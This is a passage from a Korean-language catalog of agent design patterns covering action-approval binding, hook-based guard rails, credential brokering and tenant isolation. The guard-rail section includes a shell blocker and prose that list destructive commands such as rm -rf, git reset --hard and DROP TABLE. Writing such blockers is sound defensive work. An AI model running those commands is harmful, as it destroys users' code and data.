  - 미리 예측한 임계값은 측정을 통과하지 못해요. 코퍼스 하나에 대해 미리 예측한 임계값 58개 중 23개는 실제 모델에서 맞았고, **35개는 틀려서** 다시 보정해야 했어요. 이것은 코퍼스 하나의 결과이고, 다른 곳에 옮겨 쓸 수 있는 실패율이 아니에요. 임계값에 의존하기 전에, 배포 환경에서 독립적으로 레이블을 붙인 사례로 임계값을 측정해요.
- **확인되지 않음 / 불분명:** 하나로 합친 질문과 나눈 질문 사이의 신뢰도 차이가 모델 계열과 크기에 상관없이 유지되는지 몰라요. 결정을 어디까지 나누면 리듀서가 틀린 부분이 되는지 몰라요. 더 작은 로컬 모델이 좁은 질문에 충분히 잘 답해서 게이트를 오프라인으로 실행할 수 있는지 몰라요.

### References

- Beurer-Kellner et al., *Design Patterns for Securing LLM Agents against Prompt Injections* (2025) — [https://arxiv.org/abs/2506.08837](https://arxiv.org/abs/2506.08837). 같은 방향을 prompt injection 쪽에서 주장해요. 보안에 중요한 결정을 모델이 통제하는 범위 밖에 둬요.
- [jevc](https://github.com/doronp/jevc) — 이 패턴의 작성자가 만든 Apache-2.0 참조 구현이에요. 산문 instruction 파일을 evidence question과 first-match reducer로 컴파일해요. verdict를 요구하는 프로그램을 lint해요. 위 숫자의 출처인 기록된 corpus도 함께 제공해요. 작성자 자신의 구현임을 밝혀요. 이 패턴은 이 구현에 의존하지 않아요.
- [deterministic-grader-in-the-loop](https://deterministic-grader-in-the-loop.md/) — 같은 대체를 admission control 대신 self-review에 적용한 패턴이에요.

---

## Exact-Action Authorization Binding

`exact-action-authorization-binding` · [View Original →](https://agentic-patterns.com/patterns/exact-action-authorization-binding/)

> 검토자에게 제시한 전체 동작에 짧은 수명의 승인을 묶음. 실행 직전 acting boundary에서 그 동작의 식별값을 다시 계산해 비교하고, 쓰기를 postcondition 검사와 idempotency receipt와 함께 한 트랜잭션으로 커밋함.

### Diagrams & Code

```javascript
profile = "example.action-binding/v1+sha256"
approved = canonicalize(profile, {
  task_id, actor, acting_surface, operation,
  target, arguments, policy_id, expires_at, nonce
})
authorization = authenticated_approve(
  domain_digest(profile, approved), profile, expires_at, nonce
)

# Later, inside the adapter that will perform the action:
verify_envelope_integrity_and_issuer(authorization)
presented = canonicalize(profile, immutable_values_used_by_adapter())

if domain_digest(profile, presented) != authorization.action_digest:
    deny("approved action changed")

atomic_compare_and_consume(authorization)  # fails on expiry, replay, or race

# For a write to a system of record, continue inside one transaction:
begin transaction
    if read_target(plan) != plan.snapshot: rollback; return DRIFT_DETECTED
    apply(plan.typed_corrections)
    if not plan.postcondition(read_target(plan)): rollback; return VERIFICATION_FAILED
    keys.mark_completed(key, result)     # same transaction as the write
    journal.append(plan, approver, result)
commit
```

```mermaid
stateDiagram-v2
    [*] --> Proposed
    Proposed --> Denied: policy DENY
    Proposed --> AwaitingApproval: policy REQUIRE_APPROVAL
    Proposed --> Approved: policy ALLOW
    AwaitingApproval --> Approved: human approves this version
    AwaitingApproval --> Proposed: plan edited (new version)
    Approved --> Executing: digest matches, key reserved
    Executing --> Completed: postcondition passes, commit
    Executing --> Approved: drift or postcondition fails, rollback
    Executing --> RecoveryRequired: lease expired, outcome ambiguous
    Completed --> Completed: replay returns stored result
```

### Problem

승인 시스템은 사람이나 policy 서비스가 tool call을 승인한 뒤 나중에 실행함. 그 사이 요청이 재구성, 변환, 재시도, 위임, 재개될 수 있어 세 가지 문제가 생김: 승인 내용과 실제 실행 내용의 차이, 큐 대기 중 다른 프로세스의 대상 변경, 재시도로 인한 이중 적용(중복이 성공하므로 오류 경로가 감지하지 못함). 일반 audit log, tool allowlist, 승인 게이트는 acting boundary가 정확한 승인 동작을 검증하지 않는 한 이 TOCTOU 간격을 막지 못함. 별도의 '이미 실행됨' 표시도 쓰기와 따로 커밋되면 한쪽만 반영되는 틈이 남음.

### Solution

승인용으로 제시한 권한 관련 필드 전체(task, approver, actor, acting surface, operation, target, arguments, policy, expiry, nonce)를 문서화된 profile로 정규화하고, 버전 있는 domain-separated digest를 계산함. 이 digest를 인증된 짧은 수명의 authorization envelope에 묶고, 실행 adapter가 실제로 쓸 불변 값으로 digest를 독립적으로 다시 계산해 비교함. 실행 전에 일회용 승인을 원자적으로 compare-and-consume하고, 불일치, 만료, 재생, 무결성 실패는 거부함. 쓰기의 경우 typed correction 계획, 결정적 policy, plan id와 버전에 묶인 승인, 비즈니스 작업에서 도출한 idempotency key를 사용함. 한 트랜잭션 안에서 대상을 다시 읽어 snapshot과 비교하고, 수정 적용, postcondition 평가, key 완료 표시와 journal 기록을 함께 커밋하며 실패 시 전체 롤백함. 강제 지점은 adapter이며, 프롬프트 지시만으로는 이 패턴이 아님.

### When to use

- 사람이나 policy 서비스가 중요한 에이전트 동작을 실행 전에 승인하는 경우
- 동작이 큐에 있는 동안 승인된 대상, 인자, 신원, 정책이 바뀔 수 있는 경우
- 승인과 실행이 서로 다른 프로세스, 서비스, 에이전트 턴에서 일어나는 경우
- 크래시나 타임아웃 뒤 에이전트 실행을 재시도, 재개, 재생할 수 있는 경우

### Avoid when

- 동작이 읽기 전용이고 영향이 작으며 민감한 데이터나 외부 상태에 영향이 없는 경우
- 승인과 실행이 바뀌지 않는 인자에 대한 하나의 나눌 수 없는 작업인 경우
- 부작용이 참여할 트랜잭션이 없는 외부 API 호출인 경우 (email, 결제 제공자)

### Trade-offs: Pros

- 올바르게 중재된 경로에서 커밋된 필드의 drift를 감지하고 거부함
- 승인 범위를 기계로 검증 가능하게 함
- 강제를 acting boundary에 모음
- 재시도, 재개, 이중 클릭 실행이 효과를 두 번 적용하지 못하고 중복이 replay로 드러남
- journal과 데이터가 함께 커밋되어 서로 어긋나지 않음
- policy가 결정적이고 모델 없이 테스트 가능함

### Trade-offs: Cons

- 인증된 envelope, 엄격한 정규화, 원자적 소비, 크래시 조정, 모든 실행 경로의 중재가 필요함
- 요청이 바뀌면 다시 승인이 필요함
- typed correction 유형마다 엔지니어링 시간이 듦
- 검증 중 대상 행을 잡아 lock 시간이 늘어남 (postcondition은 저렴한 읽기로 유지)
- alias와 비교 후 검사하지 않은 변환이 단순 구현을 무력화할 수 있음
- digest는 무결성 식별값일 뿐 인증, 권한, 실행 증명이 아니며, 손상된 approver, adapter, canonicalizer, 서명 키는 여전히 위험함
- drift 검사에는 잘 정의된 snapshot이 필요하고, key 예약 직후 크래시는 사람의 판단이 필요한 모호한 경우를 남김

### How to use it

- 승인 뒤 변경(drift)이나 재실행(replay)이 문제가 되는 동작에 적용해요. 예: 결제, 메시지, 배포, 권한 변경, 원장, 재고, 청구 테이블, 파괴적인 작업, 외부에 보이는 약속. 특히 durable workflow나 재시도하는 tool loop에서 오는 동작에 적용해요.
- 의미나 영향 범위(blast radius)를 바꿀 수 있는 필드를 모두 넣어요. tool 이름만 해시하고 수신자나 인자를 identity 밖에 두면, 승인은 형식(approval theater)이 돼요. 나중의 해석이 리소스를 바꿀 수 있으면, 승인 전에 별칭(alias)을 해석해요.
- 문서화된 canonicalization 프로필을 써요. 중복 키, 지원하지 않는 숫자 형식, 모호한 경로, 알 수 없는 필드는 거부해요. 서비스마다 다르게 정규화하지 마요.
- 승인은 짧게 유효하게 하고, 가능하면 한 번만 쓰게 해요. 승인을 인증하고, 실행 표면(acting surface)과 정책 버전에 묶어요. 그러면 더 넓은 adapter를 통한 재실행을 막아요.
- 다른 실행 경로도 같은 검증 지점을 지나게 해요. 중개 없는 CLI, 브라우저, 대체(fallback) API는 올바른 계약도 우회할 수 있어요.
- 기록용 테이블(키, journal, plan 상태)을 바뀌는 데이터와 **같은 데이터베이스**에 둬요. 다른 곳에 두면 다시 commit이 두 번 생기고, 그 사이에 틈이 생겨요. 외부 부수 효과는 재시도 전에 여전히 provider의 idempotency key나 조회가 필요해요.
- 수정용 어휘는 작고 타입이 있게 유지해요(예: `reverse_movement(id)` 또는 `set_conversion_factor(unit_id, value)`). 승인자는 plan을 SQL이 아니라 diff로 읽어야 해요. 승인자 identity는 agent가 채우는 필드가 아니라 auth 계층에서 가져와 저장해요.
- lease 시간은 평균이 아니라 현실적으로 가장 느린 실행에 맞춰 정해요. worker를 일부러 종료해서 lease 만료를 테스트해요. 서로 다른 결과(`ALREADY_EXECUTED`, `DRIFT_DETECTED`, `VERIFICATION_FAILED`, `RECOVERY_REQUIRED`)를 돌려줘요. 그러면 agent는 무작정 재시도하지 않고 올바르게 대응해요.
- 변형과 경쟁 상태를 일부러 테스트해요. target, 인자, actor, operation, 정책, 만료, nonce 중 하나를 바꿔요. 그다음 worker 두 개가 같은 승인을 쓰게 해요. 중복 실행 전에 거부되는 것을 증명해요.
- 일치하는 시도 뒤에는, 신뢰할 수 있는 상태 조회, 안정적인 handle, 독립적인 read-back으로 성공 기준을 확인해요. 관찰로 결과를 판단할 수 없으면 `unknown`을 보고해요. 승인 digest를 성공 증거로 다시 쓰지 마요.

### Evidence

- **근거 등급:** `mixed`
- **가장 가치 있는 발견:**
  - NOA Action Digest는 시도 단위의 상관 구조를 정의해요. 이 구조는 승인 기록, 파라미터 커밋먼트, 실행 허가, 1회용 nonce에서 만들어요. 하지만 이 문서는 실행 바인딩을 정의하지 않는다고 분명히 밝혀요. 또 값이 같아도 실행이나 효과를 증명하지 않는다고 말해요.
  - SCITT AI-agent action-receipt 프로필은 발급자가 인증한 행동 기록을 따로 다뤄요. 이 기록은 사전 승인, 컨트롤러가 보고한 결과, 외부 세계의 효과 주장과 분리돼요.
  - Brandur Leach의 idempotency-keys 글은 하나의 데이터베이스 안에서 멱등 요청을 처리하는 복구 지점과 원자적 단계를 정리해요.
  - microsoft/agent-framework와 mastra의 실제 보고는 승인된 에이전트 실행을 다시 이어 갈 때 부작용이 반복된 사례를 설명해요.
- **확인되지 않음 / 불명확:** fail-closed 어댑터 비교는 이 패턴이 종합한 내용이에요. 인용한 명세가 보장하는 내용은 아니에요. 운영 환경의 비교 근거는 아직 없어요. 보안은 다음 조건에 달려 있어요: 인증된 승인, 충돌에 강하고 도메인을 분리한 정규화, 원자적 소비, 검사 후 바뀌지 않는 값, 빠짐없는 중재.

### References

- Toraman et al., [*The NOA Action Digest: a Domain-Separated Correlation Value for Human-Approved Agent Actions*](https://datatracker.ietf.org/doc/html/draft-toraman-noa-action-digest-01)
- Toraman, [*A SCITT Profile for AI-Agent Action Receipts*](https://datatracker.ietf.org/doc/html/draft-noa-scitt-ai-agent-receipt-01)
- [Implementing Stripe-like Idempotency Keys in Postgres](https://brandur.org/idempotency-keys), Brandur Leach. 한 데이터베이스 안에서 멱등 요청을 처리하기 위한 복구 지점과 원자적 단계를 다뤄요.
- [Idempotent Agent Writes: Derive the Key From the Inputs, Never From the Attempt](https://www.willchan.me/blog/idempotency-for-agentic-writes), Will Chan. 에이전트/MCP 환경에서 의미 있는 입력으로 키를 만들고, 효과가 일어나기 전에 키를 먼저 점유하는 방법을 다뤄요.
- [PostgreSQL INSERT ... ON CONFLICT](https://www.postgresql.org/docs/current/sql-insert.html). 키를 예약할 때 쓰는 unique 제약 기본 기능이에요.
- [microsoft/agent-framework#3938](https://github.com/microsoft/agent-framework/issues/3938) 및 [mastra-ai/mastra#26133](https://github.com/microsoft/mastra/issues/26133). 승인된 에이전트 실행을 재개할 때 부수 효과가 반복된 실제 사례 보고예요.
- [Google AIP-151: Long-running operations](https://google.aip.dev/151) 및 [Kubernetes API conventions: spec and status](https://github.com/kubernetes/community/blob/master/contributors/devel/sig-architecture/api-conventions.md#spec-and-status). 상태 조회용 고정 작업 핸들을 다뤄요. 원하는 명세와 관찰된 상태를 나눠요.
- [LedgerGuard](https://github.com/Val1-IT/Arvanta-Ledgerguard) ([execution integrity notes](https://github.com/Val1-IT/Arvanta-Ledgerguard/blob/main/docs/architecture/execution-integrity.md)). PostgreSQL용 참조 구현이에요. **공개:** 이 패턴 항목의 작성자 중 한 명이 만들었어요. 1.0 이전 버전이고 합성 데모 시나리오만 있어요. 위 패턴은 이 구현에 의존하지 않아요.
- [Human-in-the-Loop Approval Framework](https://human-in-loop-approval-framework.md/)는 승인 게이트를 어디에 둘지 다뤄요. 이 패턴은 승인을 실제로 실행되는 작업에 묶는 방법을 다뤄요.

---

## Hook-Based Safety Guard Rails for Autonomous Code Agents

`hook-based-safety-guard-rails` · [View Original →](https://agentic-patterns.com/patterns/hook-based-safety-guard-rails/)

> PreToolUse와 PostToolUse hook에서 작은 shell script를 실행해 위험한 명령 차단, 편집 내용 lint, context 사용량 경고를 agent 추론 바깥에서 수행함.

### Diagrams & Code

```bash
# Example: dangerous command blocker (simplified)
#!/bin/bash
INPUT="$(cat)"
CMD="$(echo "$INPUT" | jq -r '.tool_input.command // empty')"

if echo "$CMD" | grep -qE 'rm\s+-rf|git\s+reset\s+--hard|git\s+clean\s+-fd'; then
  echo "BLOCKED: Destructive command detected: $(echo "$CMD" | head -c 100)"
  exit 2  # non-zero = block the tool call
fi
exit 0  # 0 = allow
```

### Problem

무인으로 실행되는 자율 code agent는 위험한 명령(`rm -rf`, `git reset --hard`)을 실행하거나, 상태 저장 없이 context window를 소진하거나, `git push`로 secret을 유출하거나, 이후 실패로 이어지는 syntax 오류를 조용히 만들 수 있음. 이런 실패에는 공통점이 있음: 간단한 자동 검사로 잡을 수 있었던 동작임. Agent는 실수를 만드는 같은 context 안에서 동작하므로 스스로 안정적으로 감시하지 못함.

### Solution

Agent framework의 hook 시스템(PreToolUse / PostToolUse event)으로 agent 추론 루프 바깥에서 실행되는 안전 검사를 넣음. 각 hook은 tool 입력이나 출력을 검사해 경고, 차단, 기록을 하는 작은 shell script임. 1) Dangerous command blocker(PreToolUse: Bash): `rm -rf`, `git reset --hard`, `DROP TABLE` 등을 pattern matching으로 찾아 실행 전에 차단하거나 경고함. 2) Syntax checker(PostToolUse: Edit/Write): 파일 편집마다 `python -m py_compile`, `bash -n`, `jq empty` 같은 linter를 실행해 50번의 tool call 뒤가 아니라 즉시 오류를 잡음. 3) Context window monitor(PostToolUse: all): tool call 수를 context 소비의 대리 지표로 세어 단계별 경고(soft → hard → critical)를 내고, context가 매우 적으면 checkpoint 파일을 자동 생성함. 4) Autonomous decision enforcer(PreToolUse: AskUserQuestion): 무인 세션에서 "계속할까요?" 질문을 막고 agent가 직접 결정하고 불확실성을 기록하게 함.

### When to use

- Code agent가 shell과 파일 쓰기 권한을 가지고 무인으로 실행됨
- 위험한 명령이나 조용한 syntax 오류가 위험 요소임
- Agent framework가 tool 사용 전후 hook을 지원함

### Avoid when

- Framework에 hook event가 없음
- 완전한 보호가 필요함 (pattern matching은 우회형 명령을 놓침)
- 모든 동작이 이미 사람 검토를 거침

### Trade-offs: Pros

- Agent context 바깥에서 실행되어 prompt injection이나 추론 실패의 영향을 받지 않음
- 언어 독립적임 (shell script는 hook을 지원하는 모든 agent framework에서 동작)
- 각 hook을 따로 배포 가능함 (하나씩 추가)
- Agent 성능 부담 없음 (hook은 밀리초 단위로 실행)

### Trade-offs: Cons

- Pattern matching은 본질적으로 불완전함 (우회형 위험 명령이 빠져나갈 수 있음)
- Tool call 수로 하는 context 모니터링은 정확한 측정이 아닌 대리 지표임
- Hook은 agent가 위험한 동작을 추론하는 것은 막지 못하고 실행만 막음
- Agent framework가 PreToolUse/PostToolUse event를 지원해야 함

### How to use it

- 에이전트의 설정 파일(예: Claude Code의 `settings.json`)에 hook을 등록해요.
- 각 hook은 독립된 셸 스크립트예요. 에이전트의 내부 상태에 의존하지 않아요.
- PreToolUse hook은 stdin으로 도구 이름과 입력을 JSON으로 받아요. 막으려면 exit code 2를 반환해요.
- PostToolUse hook은 도구 이름, 입력, 출력을 받아요. exit code 0을 반환해요(실행 후에는 hook이 경고만 할 수 있고 막을 수 없어요).
- 셸 스크립트는 가장 간단한 handler일 뿐, 유일한 handler는 아니에요. Claude Code hook은 HTTP endpoint, MCP 도구 호출, single-turn 모델 프롬프트, 실험적인 subagent handler도 지원해요. 여기서 보인 도구 사용 쌍 외에도 30개 이상의 이벤트(PreCompact, SubagentStop, PermissionRequest 등)를 지원해요.
- 위험한 명령 차단기부터 시작해요(효과가 가장 크고, 노력이 가장 적어요).

### Evidence

- **근거 등급:** `high`
- **학술적 검증:** 외부 거버넌스 계층이 필요해요. OpenAgentSafety (2025)는 안전에 취약한 작업에서 Claude-Sonnet-3.7의 안전하지 않은 행동을 51.2% 측정했고, o3-mini에서는 72.7%로 올라갔어요
- **런타임 거버넌스:** MI9 프레임워크 (2025)는 에이전트 컨텍스트 밖에서 동작하는 규칙 기반, 텔레메트리 기반 안전 로직이 행동을 효과적으로 제한할 수 있음을 검증해요
- **실행 전 검증:** CaMeL은 신뢰할 수 없는 데이터 주변의 정보 흐름을 형식적으로 분석해 설계 단계에서 프롬프트 인젝션을 막는 방식이 프롬프트 수준 방어보다 낫다는 것을 보여줘요 (Debenedetti et al., 2025)

### References

- [Claude Code Hooks documentation](https://code.claude.com/docs/en/hooks): Claude Code의 공식 hook 시스템이에요. 5가지 handler 유형(command, HTTP, MCP tool, prompt, agent)과 30개 이상의 hook 이벤트가 있어요.
- [claude-code-ops-starter](https://github.com/yurukusa/claude-code-ops-starter): 이 4가지 hook을 구현한 오픈 소스예요. 위험 점수 진단 기능이 있어요.
- [MI9: Runtime Governance Framework](https://arxiv.org/html/2508.03858v3) (2025): agentic AI용 외부 거버넌스 계층을 검증해요.
- [OpenAgentSafety](https://arxiv.org/abs/2507.06134) (2025): 안전에 취약한 작업에서 안전하지 않은 행동 비율을 측정해요. 결과는 51.2%(Claude-Sonnet-3.7)부터 72.7%(o3-mini)까지예요.
- [CaMeL: Defeating Prompt Injections by Design](https://arxiv.org/abs/2503.18813) (Debenedetti et al., 2025): 정보 흐름을 형식적으로 분석한 시스템 설계 방어 방법이에요.
- [Design Patterns for Securing LLM Agents against Prompt Injections](https://arxiv.org/abs/2506.08837) (Beurer-Kellner et al., 2025): 에이전트용 아키텍처 보안 패턴 목록이에요.

---

## Local-First Credential Broker

`local-first-credential-broker` · [View Original →](https://agentic-patterns.com/patterns/local-first-credential-broker/)

> agent에 환경 변수나 config 파일을 넘기지 않고, local broker가 network 계층에서 credential을 주입해 raw secret을 agent process 밖에 두는 방식.

### Diagrams & Code

```mermaid
graph TD
    A[AI Agent] -->|HTTPS to api.github.com| P[Local Broker Proxy 127.0.0.1]
    P -->|Inject Authorization header| G[github.com]
    P -->|Inject Bearer token| O[api.openai.com]
    V[(Encrypted Local Vault)] --> P
    R[OAuth Refresh Daemon] --> V
    G --> R
```

```python
class LocalCredentialBroker:
    def __init__(self, vault_path):
        self.vault = EncryptedVault(vault_path)
        self.providers = load_provider_registry()
        self.refresh_daemon = RefreshDaemon(self.vault, self.providers)

    def proxy_request(self, req):
        provider = self.providers.match(req.host)
        if provider is None:
            return req                                  # pass through unmodified
        cred = self.vault.get(provider.id)
        if cred is None:
            raise NotLoggedIn(provider.id)
        if cred.expires_soon():
            cred = self.refresh_daemon.refresh(cred)
        req.headers["Authorization"] = provider.format_auth(cred)
        return req
```

### Problem

AI agent는 Slack, Linear, Stripe, GitHub 같은 인증된 외부 API를 점점 더 많이 호출함. 현재 주된 방식은 환경 변수, .env 파일, 도구별 config로 raw credential을 agent에 넘기는 것임. 이 방식은 context를 통한 token 유출, OAuth refresh 부재, 도구마다 다른 credential 설정으로 인한 secret 중복 문제를 일으킴. hosted credential 서비스는 유출 문제를 해결하지만 refresh token을 제3자에 보내야 하고, 새 감사 지점과 runtime network 의존성을 추가함.

### Solution

credential을 소유하는 local credential broker process를 둠. agent는 broker가 실행하는 loopback HTTPS proxy를 통해 provider와 통신함. broker는 나가는 요청을 provider registry와 대조해 맞는 credential을 고르고, 요청이 host를 떠나기 직전에 Authorization header에 주입함. 핵심 구성 요소는 암호화된 local vault, header만 바꾸는 loopback proxy, 만료 전에 token을 갱신하는 refresh daemon, PKCE나 device code 같은 첫 로그인 흐름, JSON 기반 provider registry임. agent는 HTTPS_PROXY를 127.0.0.1:<port>로 설정하기만 하면 되고, 실제 token은 보지 못함.

### When to use

- agent가 한 번의 실행에서 인증이 필요한 SaaS API 여러 개를 호출하는 경우
- 장시간 headless 작업에서 사람 없이 OAuth2 refresh가 필요한 경우
- 대화 로그, agent trace, crash dump에 실제 token이 들어가면 안 되는 경우

### Avoid when

- agent마다 정적 API key 하나를 쓰고 교체하지 않는 경우
- 같은 host에서 사용자별 추적이 필요한 multi-tenant agent fleet
- network 접근이 전혀 없는 air-gapped 환경

### Trade-offs: Pros

- raw credential이 agent process 환경, 대화 context, crash dump에 들어가지 않음
- cron, CI, background agent 같은 headless 작업에서 사람 없이 OAuth2 refresh가 동작함
- SaaS 의존성이 없음. credential은 해당 provider로 갈 때를 빼고 사용자 기기를 떠나지 않음
- 새 provider 추가는 JSON 항목 하나로 끝나며, 호출하는 모든 agent의 code를 바꿀 필요가 없음

### Trade-offs: Cons

- 사용자 환경에 local daemon과 신뢰해야 할 local CA가 추가됨
- multi-user host에서는 vault 권한을 신중히 관리해야 함. 공유 개발 기기 상황에는 맞지 않음
- agent의 HTTP client가 proxy 설정을 따라야 함. 일부 SDK는 자체 client를 고정해 adapter가 필요함
- 한 기기가 여러 사용자를 처리하는 multi-tenant agent fleet에는 hosted gateway가 더 적합함. 이 pattern은 단일 사용자용 설계임

### How to use it

1. **vault 위치를 골라요.** 기본값으로 OS가 이미 접근을 제한하는 사용자별 디렉터리를 써요 (Linux는 `~/.config/<broker>/`, macOS는 `~/Library/Application Support/<broker>/`). 저장 데이터는 OS keychain이나 사용자 passphrase에서 만든 key로 암호화해요.
2. **provider registry를 정의해요.** agent가 가장 많이 호출하는 provider부터 시작해요. 각 항목에는 hostname 매칭, auth header 형식, token endpoint URL이 필요해요.
3. **provider마다 첫 로그인 방식을 골라요.** OAuth2 provider: 데스크톱은 browser PKCE, headless는 device code를 써요. API-key provider: 사용자가 key를 붙여 넣는 1회용 bridge 페이지를 써요. 사용자에게 agent 채팅에 secret을 붙여 넣으라고 절대 요청하지 마세요.
4. **broker를 오래 실행되는 로컬 프로세스로 돌려요.** refresh daemon이 살아 있어야 token이 만료되기 전에 갱신할 수 있어요.
5. **agent가 loopback proxy를 쓰도록 설정해요.** `HTTPS_PROXY=https://127.0.0.1:<port>`(또는 프레임워크별 설정)를 지정해요. 그리고 agent의 HTTPS client가 broker를 신뢰하도록 broker의 로컬 CA를 설치해요.
6. **경계 지점을 감사해요.** broker 안에서 모든 credential 주입(provider, request path, 시간)을 기록해요. credential 값은 절대 기록하지 마세요. 이 로그는 agent가 아니라 사용자에게 보여 줘요.

**피해야 할 함정:**

- **broker가 모르는 provider로 가는 트래픽은 proxy하지 마세요.** 기본값은 그대로 통과시키는 것이에요. 모든 outbound HTTPS를 가로채는 broker는 디버깅을 아주 어렵게 만들어요.
- **credential을 전역 registry에 저장하지 마세요.** 사용자별 vault를 써요. 같은 host의 여러 사용자가 vault 하나를 공유하면, 이 패턴이 해결하려는 유출 문제가 다시 생겨요.
- **broker 자체의 admin API를 공개 포트에 두지 마세요.** loopback에만 둬요.
- **부하 상황의 refresh를 잊지 마세요.** refresh token은 backoff를 둔 retry가 필요해요. refresh 실패는 조치할 수 있는 오류로 드러나야 해요. agent가 끝없이 다시 시도하는 조용한 401로 남으면 안 돼요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - Cloud Security Alliance의 [Agentic AI Identity & Access Management](https://cloudsecurityalliance.org/artifacts/agentic-ai-identity-and-access-management-a-new-approach) 보고서(2025-08)는 DID/VC 기반 에이전트 ID를 권장해요. 이 보고서는 프로토콜 게이트웨이에 넣는 "Adapter Enforcement Middleware"와 필요한 때만 발급하는 짧은 수명의 자격 증명도 권장해요. 이 내용은 같은 것이 아니라 가까운 내용이에요. CSA 설계는 프로토콜 어댑터에서 통제를 한곳에 모아요. 이 패턴은 사용자 자신의 loopback에서 브로커를 실행하고, 자격 증명을 제3자 서비스에 두지 않아요.
  - OWASP의 [Securing Agentic Applications Guide 1.0](https://genai.owasp.org/resource/securing-agentic-applications-guide-1-0/)은 "원본 API 키를 절대 보관하지 않는다"는 원칙을 말하지 않아요. 하지만 이 가이드의 내용은 이 패턴의 일부를 뒷받침해요. §3.1.3은 비밀 값을 코드에 직접 넣지 말라고 권해요. §3.2.8은 도구 호출에 오래 쓰는 고정 자격 증명 대신, 필요한 때만 주는 접근과 짧은 수명으로 자동 만료되는 자격 증명(OAuth 토큰, 서명된 JWT, 임시 클라우드 자격 증명)을 권장해요.
  - 이 형태를 따르는 서로 독립된 오픈소스 구현이 여러 개 2025–2026년에 나왔어요(Python, Rust, 서버 기반 변형). 이것은 한 회사의 패턴이 아니라 여러 곳이 같은 설계에 이르렀다는 것을 보여 줘요.
- **확인되지 않음 / 불분명함:**
  - 공유 개발 머신에서 장기간 동작하는 방식(여러 사용자의 POSIX 호스트, loopback을 공유하는 dev container)
  - 오래 실행되는 작업에서 갱신 실패가 실제 장애를 일으키는지에 대한 운영 데이터

### References

- [CSA — Agentic AI Identity & Access Management (2025-08)](https://cloudsecurityalliance.org/artifacts/agentic-ai-identity-and-access-management-a-new-approach)
- [OWASP — Securing Agentic Applications Guide](https://genai.owasp.org/resource/securing-agentic-applications-guide-1-0/)
- [RFC 6749 — OAuth 2.0 Authorization Framework](https://datatracker.ietf.org/doc/html/rfc6749)
- [RFC 8628 — OAuth 2.0 Device Authorization Grant](https://datatracker.ietf.org/doc/html/rfc8628)
- [RFC 7636 — Proof Key for Code Exchange (PKCE)](https://datatracker.ietf.org/doc/html/rfc7636)
- 관련 패턴: [/patterns/external-credential-sync](https://external-credential-sync.md/) — 새 자격 증명을 중개하는 대신, 기존 CLI 자격 증명을 여러 도구 사이에서 동기화할 때 써요.
- 관련 패턴: [/patterns/sandboxed-tool-authorization](https://sandboxed-tool-authorization.md/) — 인증 뒤에 에이전트가 호출할 수 있는 도구를 제한할 때 써요.
- 알려진 구현 (공개: 작성자가 첫 번째 구현을 관리해요. 스타 수는 2026년 10월 기준이에요): [agentrhq/authsome](https://github.com/agentrhq/authsome) (Python, 로컬 전용, ~100 stars), [onecli/onecli](https://github.com/onecli/onecli) (Rust, 에이전트별 scope, ~3.6k stars), [Infisical/agent-vault](https://github.com/Infisical/agent-vault) (서버 기반 변형, ~2.3k stars).

---

## Multi-Tenant Agent & Memory Isolation

`multi-tenant-agent-isolation` · [View Original →](https://agentic-patterns.com/patterns/multi-tenant-agent-isolation/)

> 에이전트의 네 가지 상태 영역(execution, retrieval·memory, cache, credential·egress) 모두에 tenant 경계를 적용하고, tenant 식별은 모델 밖에서 묶어 한 tenant의 데이터나 지시가 다른 tenant에 닿지 못하게 하는 패턴

### Diagrams & Code

```mermaid
flowchart TB
    G["Gateway: bind tenant id from the authenticated session"] --> E
    subgraph ONE["Boundary of one tenant"]
        E["Execution: runtime for each tenant session"]
        E --> M["Retrieval and memory: index or row predicate for each tenant"]
        E --> C["Cache: tenant-scoped keys"]
        E --> K["Credentials and egress: broker and allowlist for each tenant"]
    end
    L["LLM reads tenant content that can carry injected instructions"] -.->|"tool arguments are untrusted"| E
```

```javascript
def handle_request(session):
    tenant = session.tenant_id              # from authentication, never from the model
    runtime = pool.acquire(tenant)          # dedicated to this tenant
    try:
        return run_agent(runtime, tenant_context(tenant))
    finally:
        runtime.reset()                     # clear /tmp, mounts, and memory

def search_memory(query, tenant):           # the host passes tenant; the model cannot
    key = cache_key(tenant, "memory", query)
    if (hit := cache.get(key)) is not None: return hit
    rows = db.query("SELECT body FROM memories WHERE tenant_id = :t", t=tenant)
    cache.put(key, rows)
    return rows

# The tool schema has no tenant_id parameter for the model to set.
search_memory_tool = Tool("search_memory", input={query: str},
                         handler=lambda args: search_memory(args.query, current_tenant()))
```

### Problem

하나의 에이전트 배포가 많은 고객을 지원하고, 각 고객은 자기 데이터만 보아야 하며 한 고객의 콘텐츠가 다른 고객용 에이전트를 조종하면 안 됨. 대부분의 팀은 세션별 sandbox로 compute만 격리하지만, 에이전트는 execution(/tmp, 마운트, 환경 변수, warm process 메모리), retrieval·memory(vector index, 대화 저장소, episodic memory), cache(semantic response cache, tool-result cache, provider prompt cache), credential·egress(토큰, 접근 대상) 등 여러 곳에 상태를 두고 각각이 유출 지점이 됨. 모델이 모든 영역의 경로에 있고, OWASP는 공유 메모리를 통한 memory poisoning을 경고함. 프로세스 sandbox만으로는 공유 index나 공유 cache가 다른 tenant의 행을 반환하는 것을 막지 못함.

### Solution

gateway가 요청을 인증하고 tenant id를 요청 context에 한 번 묶으며, 각 영역은 그 context에서 tenant를 읽고 모델은 절대 tenant를 제공하지 않음. Execution 영역은 tenant 세션마다 별도 microVM, container, 격리 runtime을 주고 /tmp, 마운트, 환경 변수, warm process 메모리를 공유하지 않으며 세션 후 runtime을 초기화하거나 삭제함. Retrieval·memory 영역은 tenant별 index나 namespace를 쓰거나 데이터 계층에서 필수 row-level tenant 조건을 넣음(tenant별 Durable Object도 가능). Cache 영역은 semantic response, tool result, prompt·KV cache의 모든 cache key에 tenant를 포함함. Credential·egress 영역은 tenant별 broker로 credential을 발급하고 tenant별 egress allowlist를 적용함. 도구 schema에는 모델이 설정할 tenant_id 파라미터를 두지 않음.

### When to use

- 하나의 에이전트 배포가 여러 고객이나 사업 부서를 지원하는 경우
- 에이전트에 persistent memory, vector retrieval, semantic cache가 있는 경우
- 에이전트가 읽는 문서, 프롬프트, 도구 출력을 tenant가 제공하는 경우
- tenant 데이터가 tenant 경계를 넘지 못한다는 증거가 compliance에 필요한 경우

### Avoid when

- single-tenant 배포이거나, 모든 사용자가 하나의 신뢰 영역과 데이터 범위를 공유하는 경우
- 에이전트가 다루는 모든 콘텐츠가 공개 콘텐츠인 경우
